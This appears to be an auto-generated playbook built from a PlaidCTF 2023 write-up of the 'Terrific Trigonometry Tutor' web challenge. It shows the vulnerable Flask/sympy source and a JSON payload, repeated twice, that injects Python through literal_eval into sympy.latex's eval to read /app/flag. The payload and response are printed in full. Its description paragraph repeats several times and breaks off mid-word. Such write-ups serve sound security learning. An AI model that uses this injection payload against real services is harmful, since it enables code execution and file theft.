# Terrific Trigonometry Tutor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-99892DFD90DDFB7C`
> Repository: justcatthefish/ctf-writeups
> Original path: 2023-04-14-PlaidCTF2023/misc_terrific_trigonometry_tutor/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-04-14-PlaidCTF2023/misc_terrific_trigonometry_tutor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2023 04 14 PlaidCTF 2023
**Difficulty:** 

## Description

In this challenge we're presented with a simple web application that allows us to calculate trigonometric equations as well as render them in latex. We're also given the source of this application, which aside from serving static files, contains a single API route that returns latex and if possible calculates the equation: After some digging into what sympy.latex does, it ends up essentially calling eval on the given string so if we can provide our own string into expr[0] we can run arbitrary python code. To achieve that, we can use the num type of values which calls literal_eval on the value which can parse strings. The request body can look something like this: Final requests look somethin

## Concept

In this challenge we're presented with a simple web application that allows us to calculate trigonometric equations as well as render them in latex. We're also given the source of this application, which aside from serving static files, contains a single API route that returns latex and if possible calculates the equation: After some digging into what sympy.latex does, it ends up essentially calling eval on the given string so if we can provide our own string into expr[0] we can run arbitrary python code. To achieve that, we can use the num type of values which calls literal_eval on the value which can parse strings. The request body can look something like this: Final requests look somethin

## Objective

Reproduce the documented solution for Terrific Trigonometry Tutor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

python, strings, file

## Phases

### exploitation: Solution

In this challenge we're presented with a simple web application that allows us to calculate trigonometric equations as well as render them in latex. We're also given the source of this application, which aside from serving static files, contains a single API route that returns latex and if possible calculates the equation: After some digging into what sympy.latex does, it ends up essentially calling eval on the given string so if we can provide our own string into expr[0] we can run arbitrary py

```python
def postfix_calculator(inp):
    stack = []
    for (ty, val) in inp:
        if ty == 'num':
            stack.append(literal_eval(val))
        elif ty == 'var':
            stack.append(sympy.Symbol(val))
        elif ty == 'op':
            if val in regular_operators:
                a = stack.pop()
                b = stack.pop()
                stack.append(regular_operators[val](b, a))
            elif val in trig_operators:
                a = stack.pop()
                stack.append(trig_operators[val](a))
            else:
                raise ValueError("Invalid operator")
    return stack

@app.post("/compute")
def compute():
    try:
        expr = postfix_calculator(request.get_json())
        if len(expr) == 1:
            return sympy.latex(expr[0]) + r'\\=\\' + sympy.latex(sympy.simplify(expr[0]))
        else:
            return r'\quad{}'.join(map(sympy.latex, expr)) + r'\\=\\\cdots'
    except Exception as e:
        return "invalid expression"
```

**Expected:** POST /compute HTTP/1.1
Host: 127.0.0.1:1337
Content-Length: 44
Content-Type: application/json
Connection: close

[["num","\"open('/app/flag','r').read()\""]]

HTTP/1.1 200 OK
Server: gunicorn
Date: Tue, 25 Apr 2023 16:36:56 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 57

\mathtt{\text{open('/app/flag','r').read()}}\\=\\FAKEFLAG

### exploitation: Solution (command 2)

In this challenge we're presented with a simple web application that allows us to calculate trigonometric equations as well as render them in latex. We're also given the source of this application, which aside from serving static files, contains a single API route that returns latex and if possible calculates the equation: After some digging into what sympy.latex does, it ends up essentially calling eval on the given string so if we can provide our own string into expr[0] we can run arbitrary py

Documented artifact:
[
    [
        "num",
        "\"open('/app/flag','r').read()\""
    ]
]

**Expected:** POST /compute HTTP/1.1
Host: 127.0.0.1:1337
Content-Length: 44
Content-Type: application/json
Connection: close

[["num","\"open('/app/flag','r').read()\""]]

HTTP/1.1 200 OK
Server: gunicorn
Date: Tue, 25 Apr 2023 16:36:56 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 57

\mathtt{\text{open('/app/flag','r').read()}}\\=\\FAKEFLAG

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2023-04-14-PlaidCTF2023/misc_terrific_trigonometry_tutor/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2023-04-14-PlaidCTF2023/misc_terrific_trigonometry_tutor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
